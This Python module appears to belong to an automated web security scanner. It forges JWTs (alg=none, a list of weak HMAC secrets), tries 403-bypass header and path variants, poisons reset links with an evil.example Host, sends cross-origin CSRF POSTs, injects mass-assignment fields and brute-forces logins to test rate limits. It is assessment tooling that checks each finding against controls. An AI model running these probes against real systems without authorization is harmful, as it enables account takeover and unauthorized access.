"""F2 — as classes de acesso, cada uma com o seu testemunho.

A regra do F1 vale aqui igual: nenhum achado sem o pedido que o reproduz, o que tem de
ser verdade, e o controlo que tem de FALHAR. A diferenca e o que serve de controlo:
num IDOR nao e um payload benigno, e a conta atacante a pedir o proprio recurso (se o
marcador da vitima aparecer tambem ali, o marcador nao e da vitima e o achado cai).

As classes: idor (leitura cruzada), bfla (funcao de admin com conta de user), bypass403
(caminho/cabecalho que fura o 403), jwt (token forjado aceite), csrf (POST sem token e
com SameSite=None), graphql (introspeccao aberta), massassign (campo privilegiado aceite),
reset (Host poisoning), ratelimit e enum (login).
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import secrets
import urllib.parse
from typing import Any

from . import access, witness
from .contract import Candidate, Witness, write_evidence

FORM = "application/x-www-form-urlencoded"
EVIL = "https://evil.example"


def _tag(*parts: str) -> str:
    return hashlib.sha256("|".join(parts).encode()).hexdigest()[:12]


def _snap(ctx, cls: str, resp: dict, why: str = "") -> dict:
    """Guarda a resposta no run e devolve a evidencia com os nomes que os portoes leem.

    A evidencia fica no run: URL/excerpt passam pela redacao (token/cookie/senha no corpo
    ou na query nao podem ficar em claro).
    """
    url = access.redact(str(resp.get("url") or ""))
    name = "e3b-%s-%s.json" % (cls, _tag(cls, url, resp.get("sha", "")))
    ev = write_evidence(ctx, name, json.dumps(
        {"url": url, "status": resp.get("status"), "sha": resp.get("sha"),
         "len": resp.get("len"), "why": access.redact(str(why)),
         "excerpt": access.redact((resp.get("text") or "")[:1500])},
        ensure_ascii=False, indent=1)[:200_000], stage="e3b")
    return dict(ev, response_path=ev.get("path"), evidence_path=ev.get("path"))


def _cand(title: str, cwe: list[str], severity: str, endpoint: str, payload: str, ev: dict,
          w: Witness, host: str = "", note: str = "") -> Candidate:
    """Um candidato de acesso. A chave de dedup agrupa por (classe, host, titulo): um IDOR em
    vinte recursos e UM achado com vinte instancias, nao vinte achados."""
    return Candidate(stage="e3b", title=title, cwe=cwe, endpoint=endpoint, payload=payload,
                     severity=severity, confidence="proved", reachability="proved",
                     evidence=dict(ev, note=note) if note else ev, witness=w, proof="witness",
                     dedup_key=hashlib.sha256(("e3b|" + host + "|" + title).encode()).hexdigest()[:16])


def _sealed(ctx, headers: dict | None, label: str) -> dict:
    """Headers do testemunho: Cookie/Authorization/token viram placeholder.

    O valor real fica so no vault em memoria do run; o transporte instalado por
    `_install_transport` reidrata-o no replay do E4, sem o gravar no Witness.
    """
    vault = ctx.state.setdefault("access_header_vault", {})
    _install_transport(ctx)
    return access.seal_headers(headers, vault, label)


def _install_transport(ctx) -> None:
    """E4 reexecuta o Witness pelo `ctx.state['http_full']`: so o envio ve o segredo."""
    current = ctx.state.get("http_full")
    if current is None or getattr(current, "_profanus_vault", False):
        return
    vault = ctx.state.setdefault("access_header_vault", {})
    ctx.state["http_full"] = access.vault_transport(current, vault)


def _get(url: str, headers: dict | None, http, timeout: int) -> dict:
    r = witness.fetch({"method": "GET", "url": url, "headers": headers or {}}, http, timeout)
    r["url"] = url
    return r


def _post(url: str, headers: dict | None, body: str, http, timeout: int, method: str = "POST") -> dict:
    r = witness.fetch({"method": method, "url": url, "headers": headers or {},
                       "body": body}, http, timeout)
    r["url"] = url
    return r


def _host(url: str) -> str:
    return urllib.parse.urlsplit(url).netloc


def _ok(resp: dict) -> bool:
    return bool(resp.get("status")) and int(resp["status"]) < 400


def _auth(*ranks) -> bool:
    return True


# --- IDOR / BOLA -----------------------------------------------------------

def probe_idor(ctx, surf, accts, http, timeout):
    """A conta B le o recurso da conta A. Controlo: a mesma conta B no proprio recurso."""
    out: list[Candidate] = []
    peers = access.marked(accts)
    if len(peers) < 2:
        return out
    for tpl in surf.idor:
        for victim in peers:
            if not victim.ident:
                continue
            target = access.subst(tpl, surf.base, victim.ident)
            for attacker in peers:
                if attacker is victim or attacker.rank > victim.rank:
                    continue
                if not attacker.ident:
                    continue
                own = access.subst(tpl, surf.base, attacker.ident)
                if own == target:
                    continue
                r = _get(target, attacker.session(), http, timeout)
                if not _ok(r) or victim.marker not in (r.get("text") or ""):
                    continue
                c = _get(own, attacker.session(), http, timeout)
                if victim.marker in (c.get("text") or ""):
                    continue          # o marcador esta no layout: nao prova nada, cai
                ev = _snap(ctx, "idor", r, "leitura cruzada")
                w = Witness(kind="http", verifier="body_contains",
                            request={"method": "GET", "url": target,
                                     "headers": _sealed(ctx, attacker.session(),
                                                         attacker.name)},
                            expect={"contains": victim.marker, "status": 200},
                            control={"request": {"method": "GET", "url": own,
                                                  "headers": _sealed(ctx, attacker.session(),
                                                         attacker.name)},
                                     "expect": {"contains": victim.marker, "status": 200}},
                            samples=2,
                            note="%s le o recurso de %s" % (attacker.name, victim.name))
                out.append(_cand(
                    "IDOR/BOLA — uma conta le o recurso de outra",
                    ["CWE-639", "CWE-284"], "high", target, victim.marker, ev, w,
                    host=_host(target),
                    note="a conta '%s' (%s) obteve o marcador da conta '%s' em %s; a mesma URL "
                         "com o id da propria conta devolveu outra coisa (%s)"
                         % (attacker.name, attacker.role, victim.name, target, c.get("status"))))
    return out


# --- BFLA ------------------------------------------------------------------

def probe_bfla(ctx, surf, accts, http, timeout):
    """A funcao de admin corre para a conta de menor privilegio.

    Precisa de tres provas: o admin ve a funcao (admin_marker), a conta de baixo tambem,
    e o anonimo NAO (o controlo). Sem a terceira, e 'falta de autenticacao', outra classe.
    """
    out: list[Candidate] = []
    marker = surf.admin_marker
    if not marker:
        return out
    admin = access.highest(accts)
    lows = access.lowest(accts)
    if admin is None or not lows or admin.rank == lows[0].rank:
        return out
    low = lows[0]
    for url in surf.admin:
        r_admin = _get(url, admin.session(), http, timeout)
        if marker not in (r_admin.get("text") or ""):
            continue
        r_low = _get(url, low.session(), http, timeout)
        if not _ok(r_low) or marker not in (r_low.get("text") or ""):
            continue
        r_anon = _get(url, {}, http, timeout)
        if _ok(r_anon) and marker in (r_anon.get("text") or ""):
            continue          # aberta a toda a gente: e falta de auth, nao BFLA
        ev = _snap(ctx, "bfla", r_low, "conta de menor privilegio na funcao de admin")
        w = Witness(kind="http", verifier="body_contains",
                    request={"method": "GET", "url": url,
                             "headers": _sealed(ctx, low.session(), low.name)},
                    expect={"contains": marker, "status": 200},
                    control={"request": {"method": "GET", "url": url, "headers": {}},
                             "expect": {"contains": marker, "status": 200}},
                    samples=2,
                    note="%s (%s) executa a funcao de %s" % (low.name, low.role, admin.role))
        out.append(_cand(
            "BFLA — funcao de administracao executada por conta sem privilegio",
            ["CWE-285", "CWE-269"], "high", url, low.role, ev, w, host=_host(url),
            note="admin '%s' %s; '%s' (%s) %s; anonimo %s"
                 % (admin.name, r_admin.get("status"), low.name, low.role,
                    r_low.get("status"), r_anon.get("status"))))
    return out


# --- 401/403 bypass --------------------------------------------------------

def _encode_last(path: str) -> str:
    """O ultimo segmento com o primeiro caracter em %xx: o WAF ve outra coisa, o router nao."""
    segs = [s for s in path.split("/") if s]
    if not segs:
        return path
    last = segs[-1]
    segs[-1] = "%%%02x" % ord(last[0]) + last[1:]
    return "/" + "/".join(segs)


def _variants(url: str) -> list[tuple[str, str, dict[str, str]]]:
    """(nome, URL, cabecalhos). Os truques que os proxies e frameworks de facto caem."""
    p = urllib.parse.urlsplit(url)
    path = p.path or "/"
    head = p.scheme + "://" + p.netloc
    enc = _encode_last(path)
    out = [
        ("slash", url.rstrip("/") + "/", {}),
        ("dot", url.rstrip("/") + "/.", {}),
        ("semicolon", url.rstrip("/") + ";", {}),
        ("double-slash", head + "//" + path.strip("/"), {}),
        ("dotdot-semicolon", head + path.replace("/", "/..;/", 1), {}),
        ("encoded-last", head + enc, {}),
        ("x-original-url", url, {"X-Original-URL": path}),
        ("x-rewrite-url", url, {"X-Rewrite-URL": path}),
        ("x-forwarded-for", url, {"X-Forwarded-For": "127.0.0.1"}),
        ("x-custom-ip", url, {"X-Custom-IP-Authorization": "127.0.0.1"}),
        ("x-real-ip", url, {"X-Real-IP": "127.0.0.1"}),
        ("x-host", url, {"X-Forwarded-Host": "127.0.0.1"}),
    ]
    # um cabecalho muda o pedido sem mudar a URL: o filtro antigo deitava fora os melhores.
    return [(n, u, h) for n, u, h in out if u and (u != url or h)]


def probe_bypass(ctx, surf, accts, http, timeout):
    """A pagina que da 403 e a mesma que da 200 com o caminho/cabecalho certo."""
    out: list[Candidate] = []
    marker = surf.admin_marker
    lows = access.lowest(accts)
    sess = lows[0].session() if lows else {}
    for url in surf.admin:
        base = _get(url, sess, http, timeout)
        if not base.get("status") or int(base["status"]) < 400:
            continue          # nao esta protegida por codigo: BFLA ou falta de auth trata disso
        if marker and marker in (base.get("text") or ""):
            continue
        for name, variant, hdrs in _variants(url):
            r = _get(variant, dict(sess, **hdrs), http, timeout)
            if not _ok(r):
                continue
            if marker and marker not in (r.get("text") or ""):
                continue
            ev = _snap(ctx, "bypass403", r, "bypass por " + name)
            w = Witness(kind="http", verifier="body_contains",
                        request={"method": "GET", "url": variant,
                                 "headers": _sealed(ctx, dict(sess, **hdrs),
                                                     lows[0].name if lows else "anon")},
                        expect={"contains": marker or "", "status": 200},
                        # o controlo NAO leva o cabecalho do truque: senao o bypass
                        # viaja com ele e o controlo passa por construcao (medido).
                        control={"request": {"method": "GET", "url": url,
                                             "headers": _sealed(
                                                 ctx, dict(sess),
                                                 lows[0].name if lows else "anon")},
                                 "expect": {"contains": marker or "", "status": 200}},
                        samples=2, note="bypass " + name)
            out.append(_cand(
                "Bypass de 401/403 — o recurso protegido abre com " + name,
                ["CWE-863", "CWE-285"], "high", variant, name, ev, w, host=_host(url),
                note="%s -> %s; o pedido normal -> %s" % (name, r.get("status"), base.get("status"))))
            if marker:
                break             # um bypass por endpoint chega: o achado e a classe
    return out


# --- JWT -------------------------------------------------------------------

JWT = re.compile(r"eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*")
WEAK = ["secret", "changeme", "password", "jwt", "key", "123456", "test", "dev",
        "supersecret", "s3cr3t", "mysecret", "profanus", "admin", "jwtsecret"]
ROLEISH = ("role", "roles", "is_admin", "admin", "scope", "scopes", "groups", "group", "type")


def _b64(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def _unb64(text: str) -> bytes:
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def _jwt_in(headers: dict) -> tuple[str, str]:
    """(nome do cabecalho, token) do primeiro JWT na sessao."""
    for name, value in (headers or {}).items():
        m = JWT.search(str(value))
        if m:
            return name, m.group(0)
    return "", ""


def _forge(payload: dict, header: dict, secret: str | None) -> str:
    head = _b64(json.dumps(header, separators=(",", ":")).encode())
    body = _b64(json.dumps(payload, separators=(",", ":")).encode())
    if secret is None:
        return head + "." + body + "."
    sig = hmac.new(secret.encode(), (head + "." + body).encode(), hashlib.sha256).digest()
    return head + "." + body + "." + _b64(sig)


def probe_jwt(ctx, surf, accts, http, timeout):
    """Um token forjado (alg=none, HMAC fraco, ou assinatura nao verificada) abre a funcao de admin."""
    out: list[Candidate] = []
    marker = surf.admin_marker
    if not marker or not surf.admin:
        return out
    admin = access.highest(accts)
    admin_role = (admin.role if admin else "admin") or "admin"
    url = surf.admin[0]
    for low in access.lowest(accts):
        hname, token = _jwt_in(low.headers)
        if not token:
            continue
        try:
            header = json.loads(_unb64(token.split(".")[0]))
            payload = json.loads(_unb64(token.split(".")[1]))
        except Exception:                                  # noqa: BLE001
            continue
        if not isinstance(payload, dict):
            continue
        base = _get(url, low.session(), http, timeout)
        if _ok(base) and marker in (base.get("text") or ""):
            continue          # a conta de baixo ja entra: o achado e BFLA, nao JWT
        claims = {k: v for k, v in payload.items() if k.lower() in ROLEISH}
        if not claims:
            claims = {"role": None}
        escal = {k: admin_role for k in claims}
        if "is_admin" in escal:
            escal["is_admin"] = True
        forged_payload = dict(payload, **escal)
        if "exp" in forged_payload and isinstance(forged_payload["exp"], int):
            pass
        else:
            forged_payload["exp"] = 4102444800
        tries: list[tuple[str, str]] = [
            ("alg-none", _forge(forged_payload, dict(header, alg="none"), None))]
        for secret in WEAK:
            tries.append(("hmac-" + secret,
                          _forge(forged_payload, dict(header, alg="HS256"), secret)))
        tries.append(("assinatura-original",
                      token.split(".")[0] + "." + forged_payload_b64(forged_payload)
                      + "." + (token.split(".")[2] if token.count(".") == 2 else "")))
        for name, forged in tries:
            # troca-se o token DENTRO do valor do cabecalho: o 'Bearer ' tem de ficar,
            # senao o pedido muda de esquema e o 401 nao prova nada sobre o JWT.
            hdrs = dict(low.session())
            hdrs[hname] = str(low.headers.get(hname, "")).replace(token, forged)
            r = _get(url, hdrs, http, timeout)
            if not _ok(r) or marker not in (r.get("text") or ""):
                continue
            ev = _snap(ctx, "jwt", r, "token forjado aceite: " + name)
            w = Witness(kind="http", verifier="body_contains",
                        request={"method": "GET", "url": url,
                                 "headers": _sealed(ctx, hdrs, low.name)},
                        expect={"contains": marker, "status": 200},
                        control={"request": {"method": "GET", "url": url,
                                             "headers": _sealed(ctx, low.session(),
                                                                 low.name)},
                                 "expect": {"contains": marker, "status": 200}},
                        samples=2, note="token forjado: " + name)
            out.append(_cand(
                "JWT — token forjado aceite (" + name + ")",
                ["CWE-347", "CWE-287"], "critical" if "none" in name else "high",
                url, name, ev, w, host=_host(url),
                note="claims adulteradas: %s; o token original de '%s' -> %s"
                     % (json.dumps(escal), low.name, base.get("status"))))
            break
    return out


def forged_payload_b64(payload: dict) -> str:
    return _b64(json.dumps(payload, separators=(",", ":")).encode())


# --- CSRF ------------------------------------------------------------------

def _has_token(body: str) -> bool:
    return any(access.TOKENS.match(k) for k, _v in
               urllib.parse.parse_qsl(body or "", keep_blank_values=True))


def probe_csrf(ctx, surf, accts, http, timeout):
    """Um POST que muda estado, aceite com o cookie e sem token, com Origin de fora."""
    out: list[Candidate] = []
    for low in access.lowest(accts):
        if low.bearer():
            continue                      # um form cross-site nao manda Authorization
        if low.samesite() in ("strict", "lax"):
            continue                      # o proprio browser segura o cookie
        for p in surf.post:
            body = str(p.get("body") or "")
            if _has_token(body):
                continue
            url = access.subst(str(p.get("url") or ""), surf.base, low.ident)
            if not url:
                continue
            hdrs = {"Cookie": low.cookie_header(), "Origin": EVIL, "Content-Type": FORM}
            hdrs.update({k: v for k, v in low.session().items() if k.lower() != "cookie"})
            r = _post(url, hdrs, body, http, timeout, str(p.get("method") or "POST"))
            if r.get("status") not in (200, 201, 204):
                continue
            anon = _post(url, {"Origin": EVIL, "Content-Type": FORM}, body, http, timeout,
                         str(p.get("method") or "POST"))
            if anon.get("status") in (200, 201, 204):
                continue                  # sem cookie tambem passa: nao prova que o cookie autorizou
            ev = _snap(ctx, "csrf", r, "POST aceite com Origin de fora")
            w = Witness(kind="http", verifier="status",
                        request={"method": str(p.get("method") or "POST"), "url": url,
                                 "headers": _sealed(ctx, hdrs, low.name), "body": body},
                        expect={"status": [200, 201, 204]},
                        control={"request": {"method": str(p.get("method") or "POST"),
                                             "url": url,
                                             "headers": {"Origin": EVIL,
                                                         "Content-Type": FORM},
                                             "body": body},
                                 "expect": {"status": [200, 201, 204]}},
                        samples=2,
                        note="POST sem token CSRF, SameSite=%s, aceite com Origin externo"
                             % (low.samesite() or "ausente"))
            out.append(_cand(
                "CSRF — POST que muda estado aceite sem token e com Origin externo",
                ["CWE-352"], "medium", url, "Origin: " + EVIL, ev, w, host=_host(url),
                note="SameSite do cookie de sessao: %s; sem cookie -> %s"
                     % (low.samesite() or "ausente", anon.get("status"))))
    return out


# --- GraphQL ---------------------------------------------------------------

INTROSPECT = '{"query":"query{__schema{queryType{name}}}"}'
BROKEN = '{"query":"query{__profanus_nope}"}'


def probe_graphql(ctx, surf, accts, http, timeout):
    """A introspeccao aberta num endpoint GraphQL: o schema inteiro e publico."""
    out: list[Candidate] = []
    hdrs = {"Content-Type": "application/json"}
    for url in surf.graphql:
        r = _post(url, hdrs, INTROSPECT, http, timeout)
        if "__schema" not in (r.get("text") or ""):
            continue
        c = _post(url, hdrs, BROKEN, http, timeout)
        if "__schema" in (c.get("text") or ""):
            continue                  # a palavra esta no layout: nao prova introspeccao
        ev = _snap(ctx, "graphql", r, "introspeccao aberta")
        w = Witness(kind="http", verifier="body_contains",
                    request={"method": "POST", "url": url, "headers": hdrs,
                             "body": INTROSPECT},
                    expect={"contains": "__schema", "status": 200},
                    control={"request": {"method": "POST", "url": url, "headers": hdrs,
                                         "body": BROKEN},
                             "expect": {"contains": "__schema", "status": 200}},
                    samples=2, note="introspeccao GraphQL aberta")
        out.append(_cand("GraphQL — introspeccao aberta (schema exposto)", ["CWE-200"], "low",
                         url, INTROSPECT, ev, w, host=_host(url)))
    return out


# --- mass assignment -------------------------------------------------------

def probe_massassign(ctx, surf, accts, http, timeout):
    """Um campo que o cliente nao devia poder escrever e aceite pelo servidor. A prova e o
    valor unico: ninguem mais no mundo o podia ter escrito.

    Se o valor fica gravado no perfil, o testemunho e o GET do perfil e o controlo e o GET
    do perfil de OUTRA conta — se o valor la estiver, e um eco global e o achado cai. Sem
    essa separacao o controlo passava por construcao (o segundo POST ja encontrava o valor
    que o primeiro tinha gravado).
    """
    out: list[Candidate] = []
    for p in surf.post:
        fields = p.get("fields") or {}
        if not fields:
            continue
        for low in access.lowest(accts):
            val = "zqx" + secrets.token_hex(4)
            extra = {str(k): (val if str(v) in ("*", "{zqx}") else str(v)) for k, v in fields.items()}
            body = str(p.get("body") or "")
            body += ("&" if body else "") + urllib.parse.urlencode(extra)
            url = access.subst(str(p.get("url") or ""), surf.base, low.ident)
            hdrs = {"Cookie": low.cookie_header(), "Content-Type": FORM}
            hdrs.update({k: v for k, v in low.session().items() if k.lower() != "cookie"})
            r = _post(url, hdrs, body, http, timeout, str(p.get("method") or "POST"))
            if r.get("status") not in (200, 201, 204):
                continue
            persisted = False
            if low.marker_url:
                g = _get(low.marker_url, low.session(), http, timeout)
                persisted = val in (g.get("text") or "")
            if not persisted and val not in (r.get("text") or ""):
                continue
            sib = next((a for a in accts if a.ok and a is not low and a.marker_url
                        and not a.bearer()), None)
            if persisted and sib is not None:
                sg = _get(sib.marker_url, sib.session(), http, timeout)
                if val in (sg.get("text") or ""):
                    continue          # o valor esta no perfil de outra conta: nao e deste
                ev = _snap(ctx, "massassign", g, "campo extra gravado: " + json.dumps(extra))
                w = Witness(kind="http", verifier="body_contains",
                            request={"method": "GET", "url": low.marker_url,
                                     "headers": _sealed(ctx, low.session(), low.name)},
                            expect={"contains": val, "status": 200},
                            control={"request": {"method": "GET", "url": sib.marker_url,
                                                 "headers": _sealed(ctx, sib.session(), sib.name)},
                                     "expect": {"contains": val, "status": 200}},
                            samples=2, note="gravado por " + url)
                out.append(_cand(
                    "Mass assignment — campo privilegiado aceite no perfil",
                    ["CWE-915", "CWE-269"], "high", url, json.dumps(extra), ev, w,
                    host=_host(url),
                    note="persistiu no perfil de '%s' (%s); o perfil de '%s' nao o tem"
                         % (low.name, low.marker_url, sib.name)))
                continue
            ev = _snap(ctx, "massassign", r, "campo extra aceite: " + ",".join(extra))
            w = Witness(kind="http", verifier="body_contains",
                        request={"method": str(p.get("method") or "POST"), "url": url,
                                 "headers": _sealed(ctx, hdrs, low.name), "body": body},
                        expect={"contains": val, "status": [200, 201, 204]},
                        control={"request": {"method": str(p.get("method") or "POST"),
                                             "url": url,
                                             "headers": _sealed(ctx, hdrs, low.name),
                                             "body": str(p.get("body") or "")},
                                 "expect": {"contains": val, "status": [200, 201, 204]}},
                        samples=2,
                        note="campos: " + json.dumps(extra))
            out.append(_cand(
                "Mass assignment — campo privilegiado aceite no perfil",
                ["CWE-915", "CWE-269"], "high" if persisted else "medium", url,
                json.dumps(extra), ev, w, host=_host(url),
                note=("persistiu no perfil" if persisted else "so ecoou na resposta")))
    return out


# --- reset poisoning -------------------------------------------------------

def probe_reset(ctx, surf, accts, http, timeout):
    """O link do 'esqueci-me da password' sai com o Host que o atacante mandou."""
    out: list[Candidate] = []
    victim = next((a for a in access.marked(accts) if "@" in a.marker), None)
    who = victim.marker if victim else "profanus@example.com"
    for url in surf.reset:
        body = urllib.parse.urlencode({"email": who})
        hdrs = {"Host": "evil.example", "X-Forwarded-Host": "evil.example",
                "Content-Type": FORM}
        r = _post(url, hdrs, body, http, timeout)
        if "evil.example" not in (r.get("text") or ""):
            continue
        c = _post(url, {"Content-Type": FORM}, body, http, timeout)
        if "evil.example" in (c.get("text") or ""):
            continue
        ev = _snap(ctx, "reset", r, "Host poisoning aceite")
        w = Witness(kind="http", verifier="body_contains",
                    request={"method": "POST", "url": url, "headers": hdrs, "body": body},
                    expect={"contains": "evil.example", "status": 200},
                    control={"request": {"method": "POST", "url": url,
                                         "headers": {"Content-Type": FORM}, "body": body},
                             "expect": {"contains": "evil.example", "status": 200}},
                    samples=2, note="reset com Host do atacante")
        out.append(_cand(
            "Password reset poisoning — o link sai com o Host do atacante",
            ["CWE-640", "CWE-601"], "high", url, "Host: evil.example", ev, w,
            host=_host(url)))
    return out


# --- rate limit ------------------------------------------------------------

ATTEMPTS = 20


def probe_ratelimit(ctx, surf, accts, http, timeout):
    """N tentativas falhadas seguidas e nenhum 429: a password pode ser adivinhada."""
    out: list[Candidate] = []
    for url in surf.login:
        user = "zqx" + secrets.token_hex(3)
        statuses: list[int] = []
        last = ""
        for i in range(ATTEMPTS):
            body = urllib.parse.urlencode({"username": user, "password": "wrong" + str(i)})
            r = _post(url, {"Content-Type": FORM}, body, http, timeout)
            statuses.append(int(r.get("status") or 0))
            last = body
        if sum(1 for s in statuses if s == 429):
            continue
        if sum(1 for s in statuses if s in (200, 201, 302, 401, 403)) < ATTEMPTS - 2:
            continue
        w = Witness(kind="http", verifier="status",
                    request={"method": "POST", "url": url,
                             "headers": {"Content-Type": FORM}, "body": last},
                    expect={"status": [200, 201, 302, 401, 403]}, samples=1,
                    note="%d tentativas falhadas, nenhum 429" % ATTEMPTS)
        ev = _snap(ctx, "ratelimit", {"url": url, "status": statuses[-1],
                                       "text": json.dumps(statuses)}, "sem 429")
        out.append(_cand(
            "Login sem limite de tentativas (forca bruta viavel)", ["CWE-307"], "medium",
            url, str(ATTEMPTS) + " x", ev, w, host=_host(url),
            note="%d tentativas: %s" % (ATTEMPTS, json.dumps(statuses))))
    return out


# --- enumeracao de utilizadores -------------------------------------------

ENUM_PAT = re.compile(r"(?i)(not found|nao encontrad|não encontrad|no such user|unknown user|"
                      r"user does not exist|utilizador inexistente|usuario inexistente|"
                      r"invalid user|user not found)")
PW_PAT = re.compile(r"(?i)(incorrect|invalid|wrong|errad|inv[aá]lid|senha|password)")


def probe_enum(ctx, surf, accts, http, timeout):
    """A resposta a um utilizador que existe difere da resposta a um que nao existe."""
    out: list[Candidate] = []
    known = ""
    for a in accts:
        pairs = dict(urllib.parse.parse_qsl(str(a.login.get("body") or "")))
        known = known or pairs.get("username") or pairs.get("email") or pairs.get("user") or ""
    if not known:
        return out
    for url in surf.login:
        unknown = "zqx" + secrets.token_hex(3)
        r_known = _post(url, {"Content-Type": FORM},
                        urllib.parse.urlencode({"username": known, "password": "wrong"}),
                        http, timeout)
        r_unknown = _post(url, {"Content-Type": FORM},
                          urllib.parse.urlencode({"username": unknown, "password": "wrong"}),
                          http, timeout)
        text = r_unknown.get("text") or ""
        m = ENUM_PAT.search(text)
        if not m:
            continue
        needle = m.group(0)
        if needle.lower() in (r_known.get("text") or "").lower():
            continue
        if not PW_PAT.search(r_known.get("text") or ""):
            continue
        ev = _snap(ctx, "enum", r_unknown, "mensagem de utilizador inexistente")
        w = Witness(kind="http", verifier="body_contains",
                    request={"method": "POST", "url": url, "headers": {"Content-Type": FORM},
                             "body": urllib.parse.urlencode({"username": unknown,
                                                              "password": "wrong"})},
                    expect={"contains": needle, "status": [200, 400, 401, 403]},
                    control={"request": {"method": "POST", "url": url,
                                         "headers": {"Content-Type": FORM},
                                         "body": urllib.parse.urlencode({"username": known,
                                                                          "password": "wrong"})},
                             "expect": {"contains": needle, "status": [200, 400, 401, 403]}},
                    samples=2, note="mensagem diferente para utilizador inexistente")
        out.append(_cand(
            "Enumeracao de utilizadores no login", ["CWE-204"], "low", url, unknown, ev, w,
            host=_host(url),
            note="'%s' devolve '%s'; '%s' devolve outra coisa" % (unknown, needle, known)))
    return out


PROBES = {
    "idor": (probe_idor, 2),
    "bfla": (probe_bfla, 2),
    "bypass403": (probe_bypass, 1),
    "jwt": (probe_jwt, 1),
    "csrf": (probe_csrf, 1),
    "graphql": (probe_graphql, 0),
    "massassign": (probe_massassign, 1),
    "reset": (probe_reset, 0),
    "ratelimit": (probe_ratelimit, 0),
    "enum": (probe_enum, 1),
}


def ready(name: str, surf, accts) -> tuple[bool, str]:
    """A pre-condicao de cada classe, em palavras. Uma classe que nao pode morder diz PORQUE
    (no relatorio isso vira 'Nao testado: precisa de 2 contas com marcador'), em vez de
    aparecer como 'Passou'."""
    ok = [a for a in accts if a.ok]
    marked = [a for a in accts if a.ok and a.marker]
    lows = access.lowest(accts)
    if name == "idor":
        if len(marked) < 2:
            return False, "precisa de 2 contas com marcador (tem %d)" % len(marked)
        if len([a for a in marked if a.ident]) < 2:
            return False, "as contas nao declaram o proprio id"
        if not surf.idor:
            return False, "sem URLs de idor no intake (surface.idor)"
    elif name == "bfla":
        if not surf.admin_marker:
            return False, "sem admin_marker no intake"
        if not surf.admin:
            return False, "sem URLs de admin no intake (surface.admin)"
        hi = access.highest(accts)
        if hi is None or not lows or hi.rank == lows[0].rank:
            return False, "precisa de duas contas de papeis diferentes"
    elif name == "bypass403":
        if not surf.admin:
            return False, "sem URLs de admin no intake (surface.admin)"
    elif name == "jwt":
        if not surf.admin or not surf.admin_marker:
            return False, "sem URLs de admin / admin_marker"
        if not any(_jwt_in(a.headers)[1] for a in lows):
            return False, "nenhuma sessao traz um JWT"
    elif name == "csrf":
        if not surf.post:
            return False, "sem POSTs no intake (surface.post)"
        if not lows:
            return False, "sem conta de sessao"
        if all(a.bearer() or a.samesite() in ("strict", "lax") for a in lows):
            return False, "cookie SameSite=Strict/Lax ou auth Bearer"
    elif name == "graphql":
        if not surf.graphql:
            return False, "sem endpoint GraphQL no intake (surface.graphql)"
    elif name == "massassign":
        if not any((p.get("fields") or {}) for p in surf.post):
            return False, "sem campos a injectar (surface.post[].fields)"
        if not lows:
            return False, "sem conta de sessao"
    elif name == "reset":
        if not surf.reset:
            return False, "sem URL de reset no intake (surface.reset)"
    elif name == "ratelimit":
        if not surf.login:
            return False, "sem URL de login no intake (surface.login)"
    elif name == "enum":
        if not surf.login:
            return False, "sem URL de login no intake (surface.login)"
        if not any(urllib.parse.parse_qsl(str(a.login.get("body") or "")) for a in ok):
            return False, "sem utilizador conhecido no login das contas"
    else:
        return False, "classe desconhecida"
    return True, ""


def run_class(name: str, ctx, surf, accts, http, timeout) -> list[Candidate]:
    """Uma classe nao derruba o run: o erro fica dito e o resto continua."""
    entry = PROBES.get(name)
    if entry is None:
        return []
    fn, needs = entry
    if len([a for a in accts if a.ok]) < needs:
        return []
    _install_transport(ctx)
    try:
        return fn(ctx, surf, accts, http, timeout)
    except Exception as e:                               # noqa: BLE001
        ctx.state.setdefault("access_errors", []).append("%s: %s" % (name, repr(e)[:120]))
        return []
